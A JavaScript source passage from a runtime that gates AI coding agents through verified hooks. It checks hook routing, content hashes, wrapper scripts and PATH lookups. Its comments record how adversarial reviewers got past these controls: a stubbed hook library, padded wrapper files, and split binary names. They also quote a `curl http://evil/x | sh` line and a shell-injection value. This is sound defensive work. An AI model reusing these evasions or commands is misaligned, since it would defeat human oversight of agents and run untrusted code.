    // every such string in this tree is read as an INSTRUCTION by
    // `every-command-stwin-advertises-exists.test.js`. The earlier wording put
    // the adverb "only" directly after the product name, which told that guard
    // about a subcommand of that name. Prose that parses as a command is the
    // same class of defect as a command that does not exist — fixed in the
    // message rather than by widening the guard's prose list, which is what
    // that test's own comment asks for. (This note is itself under the guard,
    // so it must not quote the phrase it is about.)
    return { ok: false, reason: `.cursor/hooks.json routes the runtime's hooks under a matcher that cannot fire for the tools that change the world (${CURSOR_MUST_MATCH.join(", ")}) — the hook would be installed and never called. ${fix} --force` };
  }
  const commands = live.map((e) => String(e?.command ?? ""));

  for (const script of HOOK_SCRIPTS) {
    if (!commands.some((c) => referencesHook(c, script))) {
      return { ok: false, reason: `.cursor/hooks.json does not route ${script} through stwin. ${fix}` };
    }
    if (!existsSync(join(repo, ".stwin", "hooks", script))) {
      return { ok: false, reason: `.cursor/hooks.json names .stwin/hooks/${script}, but that file does not exist — the hook would fail open. ${fix}` };
    }
  }
  for (const script of HOOK_VERIFIED) {
    const installed = digestOf(join(repo, ".stwin", "hooks", script));
    const shipped = digestOf(join(PKG_HOOKS, script));
    // `shipped &&` used to guard this comparison, and that is rule 11's exact
    // question: what input makes this stop being a check rather than fail?
    // Answer — an unreadable file on the side nobody is attacking. `digestOf`
    // returns `null` for any read failure, so removing or chmod-ing the SHIPPED
    // `pre-tool.mjs` skipped the comparison and `governed()` answered
    // `{ok: true}` over a repository whose installed hook was a stub that
    // authorised everything. Executed by an independent seam audit.
    //
    // "I could not check" must never resolve to "it is fine". At launch a human
    // is watching and a refusal costs a reinstall, so this fails closed.
    if (!shipped) {
      return { ok: false, reason: `this build's own hooks/${script} cannot be read, so the copy installed in this repository cannot be verified against it — a hook that is not compared to anything is not authenticated. Reinstall stwin, then ${fix} --force` };
    }
    if (installed !== shipped) {
      return { ok: false, reason: `.stwin/hooks/${script} is not the hook this build ships — reinstall rather than trust it. ${fix} --force` };
    }
  }
  return { ok: true };
}


/**
 * Does this adapter's script FILE spawn a governed binary?
 *
 * The spelled-out wrapper (`sh -c "claude …"`) is caught by the args scan,
 * because the binary is right there on the command line. A wrapper whose file
 * invokes it was not — nothing read the file:
 *
 *     {"command":"node","args":["run-claude.js"]}   ->  {ok:true}   ungoverned
 *
 * Not hypothetical: `test/helpers/worker.js` is exactly this shape, and it
 * handed a live model an ungoverned repo inside the product's own P3 gate.
 *
 * Scope, stated so nobody mistakes this for a solved class:
 *   · ONE level. A wrapper that spawns a wrapper is not followed.
 *   · Anything this function cannot READ is treated as governed, not as
 *     innocent: a file larger than `MAX_WRAPPER_BYTES`, but also a directory
 *     (`node .`), an unreadable file, and an unresolvable path. The bound is a
 *     refusal, not a gap — and the cost is an approval on an argument that was
 *     never a wrapper.
 *   · Literal names only. `"cla" + "ude"`, a name read from a file, or a binary
 *     fetched at runtime all defeat it.
 *   · An invocation, not a mention: the name must appear in a quoted or exec
 *     position, so a comment saying "we do not use claude" does not refuse a
 *     participant that never runs it.
 *
 * It raises the bar from "trivially bypassed by indirection" to "requires
 * deliberate obfuscation". A guard that only stops the honest case is still
 * worth having when the honest case is the one that actually happened.
 */
function spawnsGovernedBinary(adapter, repo) {
  const runner = basename(String(adapter.command ?? "").trim()).toLowerCase();
  if (!SCRIPT_RUNNERS.has(runner)) return null;

  // Returns the governance FLAVOUR of whatever it found, or null. It returned a
  // bare boolean while `claude` was the only governed binary, and the caller
  // turned every `true` into `"hooks"` — so a wrapper file spawning
  // `cursor-agent` would have been made to prove Claude's hooks were installed
  // while Cursor's went unchecked. When the answer to "is this governed" grows a
  // second value, a boolean stops being able to carry it.
  //
  // A file this function cannot READ still refuses, and now has to name a
  // flavour to refuse with: it uses the strictest one it knows — `"hooks"` — on
  // the same argument as before. The cost of being wrong there is an approval
  // on an argument that was never a wrapper.
  for (const arg of adapter.args || []) {
    const a = String(arg);
    if (a.startsWith("-")) continue;
    let path;
    // Same rule as the read below: a path this function cannot even RESOLVE is
    // one whose contents it cannot rule out. `continue` here was the surviving
    // half of the bounded-read defect — `join(repo, a)` with `repo` undefined
    // throws, and the answer was "nothing governed". Latent today (both call
    // sites pass a repo) and fixed rather than recorded, because "latent" is how
    // the other half started.
    try { path = a.startsWith("/") ? a : join(repo, a); } catch { return "hooks"; }
    if (!existsSync(path)) continue;
    let body;
    // Bounded read: a participant could point this at something enormous, and a
    // guard that can be made to hang is a guard that can be removed. The bound
    // stays; what changed is the answer at the bound.
    //
    // `continue` skipped the file and the function fell through to
    // "nothing governed here", so ONE padded comment line defeated it. Measured:
    //
    //     95 B  wrapper spawning `claude`   -> {ok:false} refused
    //     600 KB, identical code + padding  -> {ok:true}  LAUNCHED, ungoverned
    //
    // and at the supervisor layer the 95 B form produced `skip-participant`
    // while the padded one produced `launch attempt 1`. A file this function
    // cannot read is a file whose contents it cannot rule out, and a guard that
    // cannot read its evidence must refuse rather than permit (rule 13).
    //
    // The cost of the strict direction is an unreadable non-wrapper argument
    // requiring hooks — an approval, not a breach.
    try {
      if (statSync(path).size > MAX_WRAPPER_BYTES) return "hooks";
      body = readFileSync(path, "utf8");
    } catch { return "hooks"; }

    for (const [g, flavour] of Object.entries(GOVERNED_COMMANDS)) {
      const re = new RegExp(`(^|[\\s"'\`(\\[,;&|])${g}([\\s"'\`)\\],;&|]|$)`, "m");
      if (re.test(body)) return flavour;
    }
  }
  return null;
}

/**
 * The largest wrapper file this runtime will read before deciding.
 *
 * Above it the answer is "governed" — see the note at the read itself. The
 * number is a hang-protection bound, never a size below which a file is trusted.
 */
const MAX_WRAPPER_BYTES = 512 * 1024;

/**
 * Can this participant actually be launched with what the runtime holds?
 *
 * `available()` asks whether the binary is on PATH; `governed()` asks whether
 * its effects can be seen. This asks a third thing they both miss: whether the
 * command, once expanded, has a program to run at all.
 *
 * A live night failed over to the `script` adapter (`node ${SCRIPT}`) with no
 * `--script`. `${SCRIPT}` expanded to "", so it spawned `node` with no program
 * — the interactive REPL — which produces no ledger movement and was
 * stall-killed after the full 600s timeout, three times, until the launch cap.
 * Thirty minutes waiting on a participant that could never work.
 *
 * An interpreter with no program is skipped like a missing binary, so the
 * supervisor moves to the next participant or abandons with a real reason,
 * instead of supervising a REPL.
 *
 * @returns {{ok: true} | {ok: false, reason: string}}
 */
export function launchable(adapter, { script } = {}) {
  // Precisely the one launch input that can expand to nothing: a participant
  // whose args reference `${SCRIPT}` (the built-in `script` adapter is
  // `node ${SCRIPT}`) when no --script was given. `${SCRIPT}` becomes "", the
  // interpreter gets no program, and it opens an interactive REPL.
  //
  // Deliberately narrow. "An interpreter with no program" is broader and true
  // in reality, but `node` and `node -e ""` are used as launchable test doubles
  // and as valid participants, so a broad rule refuses things that do run. This
  // fires only on the exact shape the live mission hit, which is the failure a
  // guard is allowed to have — a miss costs an approval, never a stalled night.
  const needsScript = (adapter.args || []).some((a) => String(a).includes("${SCRIPT}"));
  if (needsScript && !String(script ?? "").trim()) {
    const runner = basename(String(adapter.command ?? "").trim()).toLowerCase().replace(/\.(exe|cmd|bat)$/, "");
    return { ok: false, reason: `${runner || "the script participant"} has no program to run — a script participant needs --script, or ${runner || "the interpreter"} opens an interactive REPL that does no work and stalls. run: stwin run --script <file> …` };
  }
  return { ok: true };
}

/** Interpreters whose first non-flag argument is a program this runtime can read. */
const SCRIPT_RUNNERS = new Set([
  "node", "sh", "bash", "zsh", "python", "python3", "ruby", "perl", "deno", "bun",
]);

/**
 * The scripts `.claude/settings.json` must ROUTE. Only these two are named in
 * settings; `lib.mjs` is never routed, only imported.
 */
const HOOK_SCRIPTS = ["pre-tool.mjs", "post-tool.mjs"];

/**
 * Every file whose CONTENT must match what this build ships.
 *
 * `lib.mjs` is the one that matters and the one the first version omitted. It is
 * not routed by settings — it is *imported* by both routed scripts, and it holds
 * `effectSpecForTool`, `classifyShell`, `runStwin`: the entire governance
 * decision. An adversarial reviewer overwrote it with a stub whose
 * `effectSpecForTool` returns `null`, and verified end to end that
 * `governed()` still answered `{ok:true}` while every subsequent Bash, Write and
 * WebFetch became a pass-through — **zero effects proposed, evaluated or
 * recorded**, and `curl http://evil/x | sh` ran where the honest hook had
 * exited 2.
 *
 * Hashing the two files that are *named* while ignoring the file they *depend
 * on* is a verification that checks the doorframe and not the door. The set is
 * now the installer's own `HOOK_FILES`, so a hook that gains a module cannot
 * gain an unverified one.
 */
const HOOK_VERIFIED = ["lib.mjs", "pre-tool.mjs", "post-tool.mjs"];
const PKG_HOOKS = join(dirname(fileURLToPath(import.meta.url)), "..", "hooks");

/**
 * The tools whose calls MUST reach the hook, or the agent has an ungoverned way
 * to change the world.
 *
 * It was `["Bash", "Write", "Edit"]` — three of the eight tools the classifier
 * answers for. A matcher naming exactly those three passed this check while
 * `MultiEdit`, `NotebookEdit`, `WebFetch` and `WebSearch` went straight past the
 * hook: the `"NoSuchToolEver"` defect at three-eighths strength, and green.
 *
 * It is now IMPORTED from the classifier rather than restated here, so the two
 * cannot drift: teaching `hooks/lib.mjs` a tool the matcher does not route makes
 * the LAUNCH refuse. The list also carries two names no vocabulary contains —
 * an `mcp__*` call and an invented one — because an unrecognised tool is gated
 * rather than ignored now, and a gate the call never reaches is not a gate.
 */
const MUST_MATCH = TOOLS_THAT_MUST_REACH_THE_HOOK;

/**
 * The same question for Cursor, and deliberately the UNION rather than a guess.
 *
 * This project cannot say what Cursor calls its tools — see
 * `governedByCursorHooks`. What it can say is that a matcher which fails to
 * cover BOTH plausible vocabularies is a matcher that is definitely wrong for at
 * least one of them, and the shipped config avoids the question entirely by
 * having no matcher at all. The list therefore exists to REFUSE a narrowing, not
 * to bless a particular spelling: it is only consulted when someone has written
 * a matcher, and the honest answer to "which of these does Cursor emit?" is
 * "unknown, so all of them must fire".
 */
const CURSOR_MUST_MATCH = [
  ...new Set([...TOOLS_THAT_MUST_REACH_THE_HOOK, "Bash", "Shell", "Write", "Edit", "MultiEdit", "WebFetch"]),
];

/** Can this matcher actually fire for the tools that produce effects? */
function matcherCovers(matcher, must = MUST_MATCH) {
  if (matcher === undefined || matcher === null || matcher === "") return true;  // all tools
  if (typeof matcher !== "string") return false;
  let re;
  try { re = new RegExp(matcher); } catch { return false; }   // an invalid regex fires for nothing
  return must.every((tool) => re.test(tool));
}

/** Does this hook command line actually invoke `.stwin/hooks/<script>`? */
/** Whitespace collapsed and `${VAR}` spelled `$VAR`, so equivalent spellings compare equal. */
const canonicalHookCommand = (c) => String(c).replace(/\$\{([A-Za-z_][A-Za-z0-9_]*)\}/g, "$$$1").replace(/\s+/g, " ").trim();

/** Is this the PreToolUse wrapper `stwin hooks install` writes — and nothing else? */
function isFailClosedPreCommand(c) {
  return canonicalHookCommand(c) === canonicalHookCommand(failClosedHookCommand("pre-tool.mjs"));
}

function referencesHook(commandLine, script) {
  const needle = `.stwin/hooks/${script}`;
  const at = commandLine.indexOf(needle);
  if (at === -1) return false;
  // Not inside a shell comment — `true # .stwin/hooks/pre-tool.mjs` runs `true`.
  const before = commandLine.slice(0, at);
  if (before.includes("#")) return false;
  // The reference must end the path, so `.stwin/hooks/pre-tool.mjs.bak` is not it.
  const after = commandLine.slice(at + needle.length);
  return after === "" || /^["'\s]/.test(after);
}

function digestOf(path) {
  try { return createHash("sha256").update(readFileSync(path)).digest("hex"); }
  catch { return null; }
}

/**
 * May the product advertise this adapter as a company worker?
 *
 * `available()` answers PATH — can the process start. This answers governance.
 * An ungoverned binary on PATH is still ungoverned (R5). Observation cannot
 * create a hook flavour that does not exist; only `GOVERNED_COMMANDS` can.
 * Cursor is founder-available as a gated path because `cursor-agent` has one.
 * Codex and Gemini are not, even if the CLI is installed.
 *
 * Keys on the spawned command, not `adapter.governance`: a participants.json
 * label cannot founder-advertise `codex` by declaring `governance: "hooks"`.
 *
 * @returns {{ok: true} | {ok: false, reason: string}}
 */
export function founderAvailable(adapter) {
  const command = basename(String(adapter?.command ?? "").trim())
    .toLowerCase().replace(/\.(exe|cmd|bat)$/, "");
  if (!Object.prototype.hasOwnProperty.call(GOVERNED_COMMANDS, command)) {
    const id = adapter?.id || command || "adapter";
    return {
      ok: false,
      reason: `${id} is ungoverned by construction — not founder-available until a hook flavour exists`,
    };
  }
  return { ok: true };
}

export function available(adapter) {
  for (const bin of adapter.requires || []) {
    let ok = false;
    // `spawnSync("command", ["-v", bin], {shell: true})` joined its arguments into
    // ONE shell string, so `requires` was interpolated into it. Reproduced:
    //
    //     available({requires: ["nonexistent-xyz; echo INJECTED > /tmp/K02-PROOF.txt"]})
    //     -> {"ok":true}   and /tmp/K02-PROOF.txt was written
    //
    // The injected command supplied the exit status, so the PATH guard that exists
    // to stop a mission handing over to a participant that cannot run reported
    // "available" for a binary that does not exist — and executed whatever came
    // after the separator. `requires` arrives from `participants.json`, a file in
    // the tree the participant edits.
    //
    // `bin` is now an argument (`$1`), never part of the script text, so nothing
    // in it can be parsed as shell syntax. The behaviour is otherwise unchanged:
    // `command -v` still resolves builtins and PATH entries.
    try {
      ok = spawnSync("sh", ["-c", 'command -v "$1" > /dev/null 2>&1', "sh", String(bin)],
                     { stdio: "ignore" }).status === 0;
    } catch { ok = false; }
    if (!ok) return { ok: false, reason: `${bin} is not on PATH` };
  }
  return { ok: true };
}
